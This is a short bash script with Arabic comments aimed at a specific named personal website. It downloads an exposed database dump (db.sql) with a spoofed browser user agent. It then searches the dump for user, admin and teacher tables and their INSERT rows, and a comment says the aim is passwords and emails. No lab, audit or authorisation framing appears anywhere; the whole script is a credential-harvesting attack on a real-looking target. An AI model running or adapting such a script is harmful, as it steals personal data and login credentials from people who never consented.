#!/bin/bash
SITE="https://mohamed-saad-elmomaiz.com"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"

echo "=== 1. تنزيل ملف قاعدة البيانات db.sql ==="
curl -s -A "$UA" "$SITE/db.sql" -o db.sql
echo "حجم الملف: $(ls -lh db.sql | awk '{print $5}')"

echo "=== 2. عرض أول 20 سطر من الملف ==="
head -n 20 db.sql

echo -e "\n=== 3. البحث عن جدول المستخدمين (users/admin) ==="
grep -iE "CREATE TABLE.*(users|admin|teachers)" db.sql | head -5

echo -e "\n=== 4. البحث عن كلمات المرور والإيميلات ==="
# نبحث عن كلمة password في الـ INSERT statements
grep -iE "INSERT INTO.*(users|admin|teachers).*VALUES" db.sql | head -5
